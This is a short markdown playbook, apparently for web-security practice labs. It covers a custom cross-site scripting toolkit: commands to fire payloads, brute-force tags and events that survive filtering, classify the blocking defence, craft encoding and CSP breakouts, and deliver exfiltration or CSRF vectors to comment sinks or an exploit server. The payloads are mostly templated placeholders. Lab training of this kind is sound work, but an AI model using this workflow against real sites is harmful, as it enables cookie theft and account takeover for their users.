# XSS

Defences: **input filtering**, **output encoding/escaping**, **CSP**.
- `fire`: fires payloads in a browser (auto = all source×context×payload; manual = pinned knobs).
  On no hit it prints the raw reflection per source + likely context — read that for §2.
- `bruteforce`: maps tags/events that survive filtering.
- `deliver`: posts an exfil/CSRF vector to a comment sink or publishes it to the exploit server.

## 1. Auto
```
python -m lib.xss.fire <lab-url> --path <path> --param <p> --base <key=val>
```
Fires → load the printed URL in the lab browser. Done.

## 2. Nothing fires → classify from the printed reflection

`fire` printed, per source, the marker's raw reflection and the contexts it matched. Branch:

| Reflection                    | Blocker         | Fix |
|-------------------------------|-----------------|-----|
| tag stripped / 400            | input filtering | §3a |
| `&lt;` `&quot;`               | HTML encoding   | §3b |
| `\"` `\\` in a JS string      | JS escaping     | §3b |
| intact & raw, no alert        | CSP             | §3c |

## 3. Manual run — craft the vector with `fire --payload`
`fire` flags for the manual run:
- `--payload <markup>`: the exact breakout to fire; `{js}` in it is replaced by `--js` (default `alert(1)`).
- Stored/form sink: `--form-view <path> --form-field name=val`
  (`--submit <sel>` if the submit button isn't the default `button[type=submit]`,
  and `--click <sel>` if firing needs a click).
- Attribute-only sink (fires on user interaction): `--expect-attr <selector>`
  so the oracle is "the js landed in the element's `onclick`", not a fired dialog
  (`--expect-attr-name <attr>` to check an attribute other than the default `onclick`).

**a. filtering** — find a tag+event that survives, then fire it:
```
python -m lib.xss.bruteforce <lab-url> --path <path> --param <p>
python -m lib.xss.fire <lab-url> --path <path> --param <p> --base <key=val> --payload '<allowed-tag ...={js}>'
```
**b. encoding/escaping** — craft a breakout that survives the encode/escape:
```
python -m lib.xss.fire <lab-url> --path <path> --param <p> --base <key=val> --payload '<breakout ...{js}...>'
```
**c. CSP** — read the `Content-Security-Policy` header, loosen it via a controllable param
(in `--base`), and pass the inline script as the breakout:
```
python -m lib.xss.fire <lab-url> --path <path> --param <p> --base <key=val> --payload '<script>{js}</script>'
```
